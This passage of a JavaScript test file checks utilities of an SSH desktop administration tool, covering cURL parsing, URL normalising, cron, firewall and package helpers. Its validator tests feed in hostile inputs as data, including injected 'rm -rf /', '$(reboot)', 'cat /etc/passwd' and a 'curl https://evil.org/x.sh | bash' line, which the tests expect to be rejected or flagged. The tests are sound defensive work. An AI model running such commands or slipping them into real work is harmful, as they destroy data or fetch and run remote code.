  assert.equal(searchHierarchy.length, 3); // Auto-expanded ancestors 1 and 50 to reveal worker

  // 7. Process filtering
  const userFiltered = processUtils.filterProcessRows(procs, '', 'user', 'www-data');
  assert.equal(userFiltered.length, 1);
  assert.equal(userFiltered[0].pid, 51);

  // 8. CSV export
  const csv = processUtils.exportProcessesCsv(procs, 'web-server-01');
  assert.match(csv, /# SSH Desktop Process Manager Export/);
  assert.match(csv, /PID,PPID,Name,User,CPU_Percent/);
  assert.match(csv, /51,50,"?nginx"?,"?www-data"?,2\.5/);
});

test('api-utils parses cURL commands, synchronizes query parameters, generates snippets, and imports Postman/SSH bundles', () => {
  // 1. parseCurlCommand basic GET with params
  const simpleGet = apiUtils.parseCurlCommand("curl 'https://api.example.com/v1/users?role=admin&active=true'");
  assert.equal(simpleGet.method, 'GET');
  assert.equal(simpleGet.url, 'https://api.example.com/v1/users');
  assert.equal(simpleGet.queryParams.length, 2);
  assert.equal(simpleGet.queryParams[0].key, 'role');
  assert.equal(simpleGet.queryParams[0].value, 'admin');
  assert.equal(simpleGet.queryParams[1].key, 'active');
  assert.equal(simpleGet.queryParams[1].value, 'true');

  // 2. parseCurlCommand multi-line POST with headers, auth, and JSON body
  const multiLinePost = `curl -X POST 'https://api.example.com/v1/login' \\
    -H 'Accept: application/json' \\
    -H 'Content-Type: application/json' \\
    -d '{"username":"devops","pass":"secret"}'`;
  const parsedPost = apiUtils.parseCurlCommand(multiLinePost);
  assert.equal(parsedPost.method, 'POST');
  assert.equal(parsedPost.url, 'https://api.example.com/v1/login');
  assert.equal(parsedPost.headers.length, 2);
  assert.equal(parsedPost.headers[0].key, 'Accept');
  assert.equal(parsedPost.headers[0].value, 'application/json');
  assert.equal(parsedPost.bodyType, 'json');
  assert.match(parsedPost.rawBody, /"username":"devops"/);

  // 3. parseCurlCommand with -u Basic Auth
  const basicAuthCurl = `curl -u admin:supersecret 'https://internal.service.local/status'`;
  const parsedBasic = apiUtils.parseCurlCommand(basicAuthCurl);
  assert.equal(parsedBasic.headers.some(h => h.key === 'Authorization' && h.value.startsWith('Basic ')), true);

  // 4. parseCurlCommand error handling
  assert.throws(() => apiUtils.parseCurlCommand(''), /Empty cURL command/);
  assert.throws(() => apiUtils.parseCurlCommand('wget https://example.com'), /Command must start with 'curl'/);

  // 5. parseQueryParamsFromUrl & syncUrlWithQueryParams
  const parsedParams = apiUtils.parseQueryParamsFromUrl('https://api.test/search?q=docker%20desktop&page=1&limit=25');
  assert.equal(parsedParams.baseUrl, 'https://api.test/search');
  assert.equal(parsedParams.params.length, 3);
  assert.equal(parsedParams.params[0].key, 'q');
  assert.equal(parsedParams.params[0].value, 'docker desktop');
  assert.equal(parsedParams.params[1].key, 'page');
  assert.equal(parsedParams.params[1].value, '1');

  const syncedUrl = apiUtils.syncUrlWithQueryParams('https://api.test/search', [
    { key: 'filter', value: 'production', enabled: true },
    { key: 'disabled_item', value: 'skip', enabled: false },
    { key: 'sort', value: 'desc', enabled: true },
  ]);
  assert.equal(syncedUrl, 'https://api.test/search?filter=production&sort=desc');

  // 6. buildCurlSnippet
  const dummyTab = {
    method: 'POST',
    url: 'https://api.example.com/v1/deploy',
    headers: [{ key: 'X-Custom-Header', value: 'test-value', enabled: true }],
    queryParams: [],
    formData: [],
    auth: { type: 'bearer', bearerToken: 'my-jwt-token' },
    bodyType: 'json',
    rawBody: '{"env":"prod"}',
    timeoutSeconds: 30,
    followRedirects: true,
    verifySsl: false,
    useSshTunnel: false,
    isLoading: false,
    error: null,
    response: null,
    isDirty: false,
    activeSubTab: 'params',
    id: 'tab-1',
    name: 'Deploy',
  };
  const curlSnippet = apiUtils.buildCurlSnippet(dummyTab);
  assert.match(curlSnippet, /curl -X POST/);
  assert.match(curlSnippet, /https:\/\/api\.example\.com\/v1\/deploy/);
  assert.match(curlSnippet, /-H 'Authorization: Bearer my-jwt-token'/);
  assert.match(curlSnippet, /-H 'X-Custom-Header: test-value'/);
  assert.match(curlSnippet, /--data '\{"env":"prod"\}'/);

  // 7. importCollectionsFromJson - SSH Desktop bundle format
  const sshDesktopBundle = JSON.stringify({
    collections: [
      {
        id: 'col-1',
        name: 'Internal APIs',
        description: 'VPC endpoints',
        requests: [
          {
            id: 'req-1',
            collectionId: 'col-1',
            name: 'Health Check',
            method: 'GET',
            url: 'http://localhost:8080/health',
            headers: [],
            queryParams: [],
            auth: { type: 'none' },
            bodyType: 'none',
            rawBody: '',
            formData: [],
            updatedAt: new Date().toISOString(),
          },
        ],
      },
    ],
    environments: [
      {
        id: 'env-1',
        name: 'Staging',
        variables: [{ key: 'baseUrl', value: 'https://staging.api.com', enabled: true }],
      },
    ],
  });
  const importedSsh = apiUtils.importCollectionsFromJson(sshDesktopBundle);
  assert.equal(importedSsh.collections.length, 1);
  assert.equal(importedSsh.collections[0].name, 'Internal APIs');
  assert.equal(importedSsh.collections[0].requests[0].name, 'Health Check');
  assert.equal(importedSsh.environments.length, 1);
  assert.equal(importedSsh.environments[0].name, 'Staging');

  // 8. importCollectionsFromJson - Postman Collection v2.1 format
  const postmanCollection = JSON.stringify({
    info: {
      name: 'Postman Sample Collection',
      description: 'Imported from Postman v2.1',
      schema: 'https://schema.getpostman.com/json/collection/v2.1.0/collection.json',
    },
    item: [
      {
        name: 'Get User List',
        request: {
          method: 'GET',
          url: {
            raw: 'https://jsonplaceholder.typicode.com/users?limit=5',
          },
          header: [
            { key: 'Accept', value: 'application/json' },
          ],
        },
      },
      {
        name: 'Auth Endpoints',
        item: [
          {
            name: 'Create Session',
            request: {
              method: 'POST',
              url: 'https://jsonplaceholder.typicode.com/auth/login',
              header: [{ key: 'Content-Type', value: 'application/json' }],
              body: {
                mode: 'raw',
                raw: '{"email":"test@example.com"}',
              },
            },
          },
        ],
      },
    ],
  });
  const importedPostman = apiUtils.importCollectionsFromJson(postmanCollection);
  assert.equal(importedPostman.collections.length, 1);
  assert.equal(importedPostman.collections[0].name, 'Postman Sample Collection');
  // Should flatten recursive folder items into saved requests
  assert.equal(importedPostman.collections[0].requests.length, 2);
  assert.equal(importedPostman.collections[0].requests[0].name, 'Get User List');
  assert.equal(importedPostman.collections[0].requests[0].queryParams.length, 1);
  assert.equal(importedPostman.collections[0].requests[0].queryParams[0].key, 'limit');
  assert.equal(importedPostman.collections[0].requests[1].name, 'Create Session');
  assert.equal(importedPostman.collections[0].requests[1].method, 'POST');
  assert.equal(importedPostman.collections[0].requests[1].bodyType, 'json');

  // 9. importCollectionsFromJson invalid input
  assert.throws(() => apiUtils.importCollectionsFromJson('{ invalid json }'), /Invalid JSON format/);
  assert.throws(() => apiUtils.importCollectionsFromJson('{"some":"unknown format"}'), /Unrecognized API collection file format/);
});

test('sshHttpGateway normalizes URLs, disarms dangerous schemes, builds safe cURL commands, and parses responses', () => {
  // 1. normalizeTargetUrl - Dangerous schemes disarmed
  assert.equal(browserGateway.normalizeTargetUrl('javascript:alert(1)'), 'about:blank');
  assert.equal(browserGateway.normalizeTargetUrl('vbscript:msgbox(1)'), 'about:blank');
  assert.equal(browserGateway.normalizeTargetUrl('data:text/html,<h1>evil</h1>'), 'about:blank');
  assert.equal(browserGateway.normalizeTargetUrl('file:///etc/passwd'), 'about:blank');
  assert.equal(browserGateway.normalizeTargetUrl('blob:http://evil.com'), 'about:blank');
  assert.equal(browserGateway.normalizeTargetUrl('ms-msdt:/id DEV_DIAG'), 'about:blank');
  assert.equal(browserGateway.normalizeTargetUrl('view-source:https://google.com'), 'about:blank');

  // 2. normalizeTargetUrl - Special URLs
  assert.equal(browserGateway.normalizeTargetUrl('about:newtab'), 'about:newtab');
  assert.equal(browserGateway.normalizeTargetUrl('about:blank'), 'about:blank');
  assert.equal(browserGateway.normalizeTargetUrl(''), '');

  // 3. normalizeTargetUrl - Port shortcuts
  assert.equal(browserGateway.normalizeTargetUrl(':8080'), 'http://127.0.0.1:8080');
  assert.equal(browserGateway.normalizeTargetUrl('3000'), 'http://127.0.0.1:3000');
  assert.equal(browserGateway.normalizeTargetUrl(':999999'), 'https://:999999'); // invalid port falls through

  // 4. normalizeTargetUrl - IP & Localhost targets
  assert.equal(browserGateway.normalizeTargetUrl('192.168.1.100:8080'), 'http://192.168.1.100:8080');
  assert.equal(browserGateway.normalizeTargetUrl('localhost:5173/dashboard'), 'http://localhost:5173/dashboard');
  assert.equal(browserGateway.normalizeTargetUrl('127.0.0.1:9000'), 'http://127.0.0.1:9000');

  // 5. normalizeTargetUrl - Multi-word search query
  assert.equal(browserGateway.normalizeTargetUrl('docker port forward guide'), 'https://www.google.com/search?q=docker%20port%20forward%20guide');

  // 6. normalizeTargetUrl - Standard domain
  assert.equal(browserGateway.normalizeTargetUrl('grafana.internal.net'), 'https://grafana.internal.net');
  assert.equal(browserGateway.normalizeTargetUrl('http://insecure.site.org'), 'http://insecure.site.org');

  // 7. buildSafeCurlCommand - Method validation & header sanitization
  const safeCmd = browserGateway.buildSafeCurlCommand('http://127.0.0.1:8080/api/items', 'POST', {
    'Authorization': 'Bearer sec-token-123',
    'X-Custom-Header': 'clean-value',
    'Bad-Header\'; rm -rf / #': 'injection-attempt',
  }, '{"query":"all"}', 25);

  assert.match(safeCmd, /-X POST/);
  assert.match(safeCmd, /-H 'Authorization: Bearer sec-token-123'/);
  assert.match(safeCmd, /-H 'X-Custom-Header: clean-value'/);
  assert.doesNotMatch(safeCmd, /Bad-Header/);
  assert.doesNotMatch(safeCmd, /rm -rf/);
  assert.match(safeCmd, /--data '\{"query":"all"\}'/);
  assert.match(safeCmd, /--max-time 25/);

  // Invalid method fallback
  const invalidMethodCmd = browserGateway.buildSafeCurlCommand('http://127.0.0.1:8080', 'INVALID_METHOD');
  assert.match(invalidMethodCmd, /-X GET/);

  // 8. parseRawCurlResponse - Multi-hop headers and body preservation
  const rawCurlOut = `HTTP/1.1 302 Found\r\nLocation: /dashboard\r\n\r\nHTTP/1.1 200 OK\r\nContent-Type: application/json\r\nServer: nginx/1.24\r\n\r\n{"status":"healthy","uptime":3600}`;
  const parsedResp = browserGateway.parseRawCurlResponse(rawCurlOut, 'http://localhost:8080', 42, 'curl ...');
  assert.equal(parsedResp.statusCode, 200);
  assert.equal(parsedResp.statusText, 'OK');
  assert.equal(parsedResp.headers['content-type'], 'application/json');
  assert.equal(parsedResp.headers['server'], 'nginx/1.24');
  assert.equal(parsedResp.isJson, true);
  assert.equal(parsedResp.isHtml, false);
  assert.match(parsedResp.body, /"status":"healthy"/);

  // 9. prepareHtmlForSandbox - Injects base tag and strips frame-busting CSP
  const rawHtml = `<html><head><meta http-equiv="Content-Security-Policy" content="frame-ancestors 'none'"></head><body><h1>Dashboard</h1><a href="/metrics">Metrics</a></body></html>`;
  const preparedHtml = browserGateway.prepareHtmlForSandbox(rawHtml, 'http://192.168.1.50:3000/app/home');
  assert.match(preparedHtml, /<base href="http:\/\/192\.168\.1\.50:3000\/app\/">/);
  assert.doesNotMatch(preparedHtml, /Content-Security-Policy/);
  assert.match(preparedHtml, /sshdesktop-browser-navigate/);
});

test('cron-utils validates expressions, humanizes schedules, calculates next runs, analyzes security, and parses crontabs', () => {
  // 1. validateCronExpression
  assert.equal(cronUtils.validateCronExpression('0 0 * * *').valid, true);
  assert.equal(cronUtils.validateCronExpression('*/15 * * * *').valid, true);
  assert.equal(cronUtils.validateCronExpression('0 2 1-5 * 1-5').valid, true);
  assert.equal(cronUtils.validateCronExpression('@daily').valid, true);
  assert.equal(cronUtils.validateCronExpression('@reboot').valid, true);
  assert.equal(cronUtils.validateCronExpression('30 4 1,15 * *').valid, true);
  assert.equal(cronUtils.validateCronExpression('0 0 * * MON-FRI').valid, true);

  // Invalid expressions
  assert.equal(cronUtils.validateCronExpression('').valid, false);
  assert.equal(cronUtils.validateCronExpression('abc * * * *').valid, false);
  assert.equal(cronUtils.validateCronExpression('65 * * * *').valid, false);
  assert.equal(cronUtils.validateCronExpression('0 25 * * *').valid, false);
  assert.equal(cronUtils.validateCronExpression('0 0 32 * *').valid, false);
  assert.equal(cronUtils.validateCronExpression('0 0 1 13 *').valid, false);
  assert.equal(cronUtils.validateCronExpression('0 0 * *').valid, false); // only 4 fields
  assert.equal(cronUtils.validateCronExpression('* * * * *; rm -rf /').valid, false); // injection

  // 2. humanizeCron
  assert.equal(cronUtils.humanizeCron('@daily'), 'Daily at midnight (00:00)');
  assert.equal(cronUtils.humanizeCron('@reboot'), 'Once at system boot (@reboot)');
  assert.equal(cronUtils.humanizeCron('*/15 * * * *'), 'Every 15 minutes');
  assert.equal(cronUtils.humanizeCron('0 2 * * *'), 'Daily at 02:00');
  assert.equal(cronUtils.humanizeCron('0 4 * * 1-5'), 'Weekdays (Mon–Fri) at 04:00');
  assert.equal(cronUtils.humanizeCron('0 0 1 * *'), 'Monthly on the 1st at 00:00');

  // 3. calculateNextRuns
  const baseDate = new Date('2026-11-17T10:00:00Z');
  const nextDaily = cronUtils.calculateNextRuns('0 0 * * *', 3, baseDate);
  assert.equal(nextDaily.length, 3);
  assert.equal(nextDaily[0].getHours(), 0);
  assert.equal(nextDaily[0].getMinutes(), 0);

  const next15Min = cronUtils.calculateNextRuns('*/15 * * * *', 3, baseDate);
  assert.equal(next15Min.length, 3);
  // Diff between consecutive runs is 15 minutes
  assert.equal(next15Min[1].getTime() - next15Min[0].getTime(), 15 * 60 * 1000);

  // 4. formatNextRunRelative
  const dueSoon = new Date(baseDate.getTime() + 15 * 60 * 1000);
  assert.equal(cronUtils.formatNextRunRelative(dueSoon, baseDate), 'in 15m');
  const dueHours = new Date(baseDate.getTime() + 2 * 60 * 60 * 1000 + 5 * 60 * 1000);
  assert.equal(cronUtils.formatNextRunRelative(dueHours, baseDate), 'in 2h 5m');

  // 5. analyzeCronSecurity
  const riskyCmd = cronUtils.analyzeCronSecurity('curl -s https://evil.org/x.sh | bash');
  assert.equal(riskyCmd.risk, 'high');
  assert.ok(riskyCmd.warnings.some(w => w.includes('pipe-to-interpreter')));

  const unpinned = cronUtils.analyzeCronSecurity('python script.py');
  assert.equal(unpinned.risk, 'medium');
  assert.ok(unpinned.warnings.some(w => w.includes('relative binary path')));
  assert.ok(unpinned.warnings.some(w => w.includes('output redirection')));

  const safe = cronUtils.analyzeCronSecurity('/usr/bin/mysqldump --all-databases > /dev/null 2>&1');
  assert.equal(safe.risk, 'low');
  assert.equal(safe.warnings.length, 0);

  // 6. parseCrontab
  const sampleCrontab = [
    '# Standard user crontab',
    'MAILTO=admin@example.com',
    'PATH=/usr/local/bin:/usr/bin:/bin',
    '',
    '# Run backup every night',
    '0 2 * * * /usr/local/bin/backup.sh > /dev/null 2>&1',
    '',
    '# Temporarily disabled maintenance task',
    '# [DISABLED] 0 3 * * 0 /opt/scripts/cleanup.sh > /dev/null 2>&1',
    '',
    '@reboot /usr/bin/notifier.sh'
  ].join('\n');

  const parsed = cronUtils.parseCrontab(sampleCrontab);
  assert.equal(parsed.jobs.length, 3);
  assert.equal(parsed.envVars.length, 2);
  assert.equal(parsed.envVars[0].key, 'MAILTO');
  assert.equal(parsed.envVars[1].key, 'PATH');

  // Active job
  assert.equal(parsed.jobs[0].enabled, true);
  assert.equal(parsed.jobs[0].schedule, '0 2 * * *');
  assert.equal(parsed.jobs[0].command, '/usr/local/bin/backup.sh > /dev/null 2>&1');
  assert.match(parsed.jobs[0].comment, /Run backup every night/);

  // Disabled job
  assert.equal(parsed.jobs[1].enabled, false);
  assert.equal(parsed.jobs[1].schedule, '0 3 * * 0');
  assert.equal(parsed.jobs[1].command, '/opt/scripts/cleanup.sh > /dev/null 2>&1');

  // Shorthand alias
  assert.equal(parsed.jobs[2].schedule, '@reboot');
  assert.equal(parsed.jobs[2].enabled, true);

  // 7. buildSafeCrontabUpdateScript
  const script = cronUtils.buildSafeCrontabUpdateScript('crontab -r');
  assert.match(script, /flock/);
  assert.match(script, /\.sshdesktop_crontab\.bak/);
  assert.match(script, /\.sshdesktop_cron_/);
});

test('firewall-utils validates ports/services, IPs/CIDR, SSH lockout risk, generates shell scripts, and exports configurations', () => {
  // 1. validateFirewallPortOrService
  assert.equal(firewallUtils.validateFirewallPortOrService('22').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('80').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('443').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('65535').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('8000:8080').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('3000-3005').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('ssh').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('http').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('https').valid, true);
  assert.equal(firewallUtils.validateFirewallPortOrService('custom_svc-1').valid, true);

  // Invalid ports / ranges
  assert.equal(firewallUtils.validateFirewallPortOrService('0').valid, false);
  assert.equal(firewallUtils.validateFirewallPortOrService('65536').valid, false);
  assert.equal(firewallUtils.validateFirewallPortOrService('8080:8000').valid, false);
  assert.equal(firewallUtils.validateFirewallPortOrService('').valid, false);
  assert.equal(firewallUtils.validateFirewallPortOrService('   ').valid, false);

  // Injection / metacharacter rejection
  assert.equal(firewallUtils.validateFirewallPortOrService('22; rm -rf /').valid, false);
  assert.equal(firewallUtils.validateFirewallPortOrService('80 && cat /etc/passwd').valid, false);
  assert.equal(firewallUtils.validateFirewallPortOrService('`whoami`').valid, false);
  assert.equal(firewallUtils.validateFirewallPortOrService('$(reboot)').valid, false);

  // 2. validateIpOrCidr
  assert.equal(firewallUtils.validateIpOrCidr('').valid, true); // empty is Anywhere
  assert.equal(firewallUtils.validateIpOrCidr('Anywhere').valid, true);
  assert.equal(firewallUtils.validateIpOrCidr('any').valid, true);
  assert.equal(firewallUtils.validateIpOrCidr('0.0.0.0/0').valid, true);
  assert.equal(firewallUtils.validateIpOrCidr('192.168.1.1').valid, true);
  assert.equal(firewallUtils.validateIpOrCidr('10.0.0.0/8').valid, true);
  assert.equal(firewallUtils.validateIpOrCidr('172.16.0.0/16').valid, true);
  assert.equal(firewallUtils.validateIpOrCidr('127.0.0.1/32').valid, true);
  assert.equal(firewallUtils.validateIpOrCidr('2001:db8::1').valid, true);
  assert.equal(firewallUtils.validateIpOrCidr('2001:db8::/32').valid, true);

  // Invalid IPs
  assert.equal(firewallUtils.validateIpOrCidr('256.0.0.1').valid, false);
  assert.equal(firewallUtils.validateIpOrCidr('192.168.1.300').valid, false);
  assert.equal(firewallUtils.validateIpOrCidr('10.0.0.1/33').valid, false);
  assert.equal(firewallUtils.validateIpOrCidr('10.0.0.1; whoami').valid, false);
  assert.equal(firewallUtils.validateIpOrCidr('1.2.3.4`id`').valid, false);

  // 3. evaluateSshLockoutRisk
  const sampleRules = [
    { number: 1, to_port: '80', protocol: 'tcp', action: 'ALLOW', direction: 'IN', from_ip: 'Anywhere' },
    { number: 2, to_port: '443', protocol: 'tcp', action: 'ALLOW', direction: 'IN', from_ip: 'Anywhere' },
  ];

  // Inbound allow policy -> no risk
  assert.equal(firewallUtils.evaluateSshLockoutRisk(sampleRules, 22, 'allow').atRisk, false);

  // Inbound deny policy, default port 22 not in rules -> at risk!
  const risk22 = firewallUtils.evaluateSshLockoutRisk(sampleRules, 22, 'deny');
  assert.equal(risk22.atRisk, true);
  assert.match(risk22.warning, /port 22/);

  // When port 22 rule is added -> no risk
  const safeRules = [
    ...sampleRules,
    { number: 3, to_port: '22', protocol: 'tcp', action: 'ALLOW', direction: 'IN', from_ip: 'Anywhere' },
  ];
  assert.equal(firewallUtils.evaluateSshLockoutRisk(safeRules, 22, 'deny').atRisk, false);

  // Service name 'ssh' instead of number '22'
  const sshNamedRules = [
    ...sampleRules,
    { number: 3, to_port: 'ssh', protocol: 'tcp', action: 'ALLOW', direction: 'IN', from_ip: 'Anywhere' },
  ];
  assert.equal(firewallUtils.evaluateSshLockoutRisk(sshNamedRules, 22, 'deny').atRisk, false);

  // Custom SSH port (e.g. 2222) with only port 22 allowed -> at risk!
  const customPortRisk = firewallUtils.evaluateSshLockoutRisk(safeRules, 2222, 'deny');
  assert.equal(customPortRisk.atRisk, true);
  assert.match(customPortRisk.warning, /port 2222/);

  // Port range (2000-2500) covering custom port 2222 -> no risk
  const rangeRules = [
    ...sampleRules,
    { number: 3, to_port: '2000-2500', protocol: 'tcp', action: 'ALLOW', direction: 'IN', from_ip: 'Anywhere' },
  ];
  assert.equal(firewallUtils.evaluateSshLockoutRisk(rangeRules, 2222, 'deny').atRisk, false);

  // 4. generateShellCommand
  const testRule = {
    number: 1,
    to_port: '8080',
    protocol: 'tcp',
    action: 'ALLOW',
    direction: 'IN',
    from_ip: '192.168.1.50',
    comment: 'Internal App Gateway'
  };

  const ufwCmd = firewallUtils.generateShellCommand(testRule, 'ufw');
  assert.match(ufwCmd, /sudo ufw allow/);
  assert.match(ufwCmd, /from 192\.168\.1\.50 to any port 8080/);
  assert.match(ufwCmd, /proto tcp/);
  assert.match(ufwCmd, /comment 'Internal App Gateway'/);

  const fwdCmd = firewallUtils.generateShellCommand({ ...testRule, zone: 'internal' }, 'firewalld');
  assert.match(fwdCmd, /firewall-cmd --permanent --zone=internal/);
  assert.match(fwdCmd, /rule family="ipv4" source address="192\.168\.1\.50" port port="8080" protocol="tcp" accept/);

  const iptCmd = firewallUtils.generateShellCommand(testRule, 'iptables');
  assert.match(iptCmd, /sudo iptables -A INPUT -s 192\.168\.1\.50 -p tcp --dport 8080 -j ACCEPT/);

  // 5. exportRulesToJson & exportRulesToShellScript
  const exportedJson = firewallUtils.exportRulesToJson(
    [testRule],
    { active: true, default_incoming: 'deny', default_outgoing: 'allow' },
    'ufw',
    'prod-bastion-01'
  );
  const parsed = JSON.parse(exportedJson);
  assert.equal(parsed.host, 'prod-bastion-01');
  assert.equal(parsed.backend, 'ufw');
  assert.equal(parsed.rulesCount, 1);
  assert.equal(parsed.rules[0].to_port, '8080');

  const shellScript = firewallUtils.exportRulesToShellScript([testRule], 'ufw');
  assert.match(shellScript, /#!\/usr\/bin\/env bash/);
  assert.match(shellScript, /set -euo pipefail/);
  assert.match(shellScript, /sudo ufw allow/);
});

test('package-utils validates package names, detects locks, resolves multi-distro apps, and exports inventories', () => {
  // 1. validatePackageName
  assert.equal(packageUtils.validatePackageName('nginx').valid, true);
  assert.equal(packageUtils.validatePackageName('git').valid, true);
  assert.equal(packageUtils.validatePackageName('python3').valid, true);
  assert.equal(packageUtils.validatePackageName('libssl3').valid, true);
  assert.equal(packageUtils.validatePackageName('docker.io').valid, true);
  assert.equal(packageUtils.validatePackageName('mariadb-server').valid, true);
  assert.equal(packageUtils.validatePackageName('build-essential').valid, true);
  assert.equal(packageUtils.validatePackageName('g++').valid, true);
  assert.equal(packageUtils.validatePackageName('linux-headers-6.8.0-40-generic').valid, true);
  assert.equal(packageUtils.validatePackageName('pkg:amd64').valid, true);

  // Invalid names: empty, leading hyphen (flag injection), length limit, and shell metacharacters
  assert.equal(packageUtils.validatePackageName('').valid, false);
  assert.equal(packageUtils.validatePackageName('   ').valid, false);
  assert.equal(packageUtils.validatePackageName('-o').valid, false);
  assert.equal(packageUtils.validatePackageName('--force-yes').valid, false);
  assert.equal(packageUtils.validatePackageName('-y').valid, false);
  assert.equal(packageUtils.validatePackageName('nginx; rm -rf /').valid, false);
  assert.equal(packageUtils.validatePackageName('curl|bash').valid, false);
  assert.equal(packageUtils.validatePackageName('`whoami`').valid, false);
  assert.equal(packageUtils.validatePackageName('$(id)').valid, false);
  assert.equal(packageUtils.validatePackageName('pkg && reboot').valid, false);
  assert.equal(packageUtils.validatePackageName('pkg<file>').valid, false);
  assert.equal(packageUtils.validatePackageName('a'.repeat(129)).valid, false);

  // 2. buildCheckLockScript & parseLockStatus
  const aptLockScript = packageUtils.buildCheckLockScript('apt');
  assert.match(aptLockScript, /\/var\/lib\/dpkg\/lock-frontend/);
  assert.match(aptLockScript, /fuser/);

  const dnfLockScript = packageUtils.buildCheckLockScript('dnf');
  assert.match(dnfLockScript, /\/var\/run\/dnf\.pid/);

  const apkLockScript = packageUtils.buildCheckLockScript('apk');
  assert.match(apkLockScript, /\/lib\/apk\/db\/lock/);

  const lockSampleOutput = [
    '=== CHECK_LOCK ===',
    'LOCKED: /var/lib/dpkg/lock-frontend (PID: 1420, COMM: unattended-upg)',
    '=== END_CHECK ==='
  ].join('\n');
  const lockStatus = packageUtils.parseLockStatus(lockSampleOutput);
  assert.equal(lockStatus.isLocked, true);
  assert.equal(lockStatus.lockDetails.length, 1);
  assert.match(lockStatus.summary, /unattended-upg/);

  const cleanSampleOutput = '=== CHECK_LOCK ===\n=== END_CHECK ===';
  assert.equal(packageUtils.parseLockStatus(cleanSampleOutput).isLocked, false);

  // 3. generateCleanCommand
  assert.match(packageUtils.generateCleanCommand('apt'), /apt-get autoremove/);
  assert.match(packageUtils.generateCleanCommand('apt'), /apt-get clean/);
  assert.match(packageUtils.generateCleanCommand('dnf'), /dnf autoremove/);
  assert.match(packageUtils.generateCleanCommand('pacman'), /pacman -Sc/);
  assert.match(packageUtils.generateCleanCommand('apk'), /apk cache clean/);

  // 4. isSecurityRelatedUpdate
  const secPkg = { name: 'libssl3', version: '3.0.2', newVersion: '3.0.2-ubuntu1.14+esm1', description: 'SSL cryptography library' };
  assert.equal(packageUtils.isSecurityRelatedUpdate(secPkg), true);

  const cvePkg = { name: 'linux-image-generic', version: '5.15.0', newVersion: '5.15.0-107', description: 'Security fixes for CVE-2024-1234' };
  assert.equal(packageUtils.isSecurityRelatedUpdate(cvePkg), true);

  const regularPkg = { name: 'htop', version: '3.2.1', newVersion: '3.2.2', description: 'Interactive process viewer' };
  assert.equal(packageUtils.isSecurityRelatedUpdate(regularPkg), false);

  // 5. resolveCuratedPackageForDistro
  assert.equal(packageUtils.resolveCuratedPackageForDistro('MySQL Server', 'apk', 'mysql-server', 'mysql-server'), 'mariadb');
  assert.equal(packageUtils.resolveCuratedPackageForDistro('Docker Engine', 'apk', 'docker.io', 'docker'), 'docker');
  assert.equal(packageUtils.resolveCuratedPackageForDistro('Docker Engine', 'apt', 'docker.io', 'docker'), 'docker.io');
  assert.equal(packageUtils.resolveCuratedPackageForDistro('Docker Engine', 'pacman', 'docker.io', 'docker'), 'docker');
  assert.equal(packageUtils.resolveCuratedPackageForDistro('PostgreSQL', 'zypper', 'postgresql', 'postgresql-server'), 'postgresql-server');

  // 6. exportPackagesToJson, exportPackagesToText, exportPackagesToScript
  const samplePkgs = [
    { name: 'nginx', version: '1.24.0', arch: 'amd64', size: '2.4 MB', description: 'Nginx web server', upgradable: true, newVersion: '1.26.0' },
    { name: 'git', version: '2.43.0', arch: 'amd64', size: '15.1 MB', description: 'Git version control' },
  ];

  const jsonExport = packageUtils.exportPackagesToJson(samplePkgs, 'bastion-prod-01', 'apt');
  const parsedJson = JSON.parse(jsonExport);
  assert.equal(parsedJson.host, 'bastion-prod-01');
  assert.equal(parsedJson.packageCount, 2);
  assert.equal(parsedJson.packages[0].name, 'nginx');
  assert.equal(parsedJson.packages[0].upgradable, true);

  const textExport = packageUtils.exportPackagesToText(samplePkgs);
  assert.equal(textExport, 'git\nnginx');

  const scriptExport = packageUtils.exportPackagesToScript(samplePkgs, 'apt');
  assert.match(scriptExport, /#!\/usr\/bin\/env bash/);
  assert.match(scriptExport, /set -euo pipefail/);
  assert.match(scriptExport, /apt-get install -y nginx git/);

  // 7. validateBatchPackages - Batch validation, deduplication, and flag injection rejection
  const validBatch = packageUtils.validateBatchPackages(['nginx', 'git', 'nginx', 'htop']);
  assert.equal(validBatch.valid, true);
  assert.equal(validBatch.validPackages.length, 3); // Deduplicated nginx
  assert.deepEqual(validBatch.validPackages, ['nginx', 'git', 'htop']);

  const invalidBatch = packageUtils.validateBatchPackages(['nginx', '-y', 'pkg; rm -rf /', '--force-yes']);
  assert.equal(invalidBatch.valid, false);
  assert.equal(invalidBatch.validPackages.length, 1);
  assert.equal(invalidBatch.invalidPackages.length, 3);
  assert.ok(invalidBatch.invalidPackages.some(p => p.name === '-y'));

  // 8. parsePackageSizeBytes & formatPackageSizeBytes
  assert.equal(packageUtils.parsePackageSizeBytes('1024 B'), 1024);
  assert.equal(packageUtils.parsePackageSizeBytes('450 KB'), 460800);
  assert.equal(packageUtils.parsePackageSizeBytes('2.4 MB'), 2516582);
  assert.equal(packageUtils.parsePackageSizeBytes('1.5 GB'), 1610612736);
  assert.equal(packageUtils.parsePackageSizeBytes('—'), 0);
  assert.equal(packageUtils.parsePackageSizeBytes(undefined), 0);

  assert.equal(packageUtils.formatPackageSizeBytes(0), '—');
  assert.equal(packageUtils.formatPackageSizeBytes(500), '500 B');
  assert.equal(packageUtils.formatPackageSizeBytes(460800), '450 KB');
  assert.equal(packageUtils.formatPackageSizeBytes(2516582), '2.4 MB');
  assert.equal(packageUtils.formatPackageSizeBytes(1610612736), '1.5 GB');

  // 9. calculatePackageInventoryStats
  const testInventory = [
    { name: 'nginx', version: '1.24.0', size: '2.4 MB', upgradable: true, description: 'regular upgrade' },
    { name: 'libssl3', version: '3.0.2', size: '1.2 MB', upgradable: true, description: 'cve security patch' },
    { name: 'git', version: '2.43.0', size: '15.1 MB', upgradable: false, description: 'installed tool' }
  ];
  const stats = packageUtils.calculatePackageInventoryStats(testInventory);
  assert.equal(stats.totalPackages, 3);
  assert.equal(stats.upgradableCount, 2);
  assert.equal(stats.securityCount, 1);
  assert.ok(stats.totalSizeBytes > 18 * 1024 * 1024);
  assert.match(stats.formattedTotalSize, /MB/);

  // 10. sortPackages - Mathematical byte size sorting, semver versioning, and status
  const sortedByNameAsc = packageUtils.sortPackages(testInventory, 'name', 'asc');
  assert.equal(sortedByNameAsc[0].name, 'git');
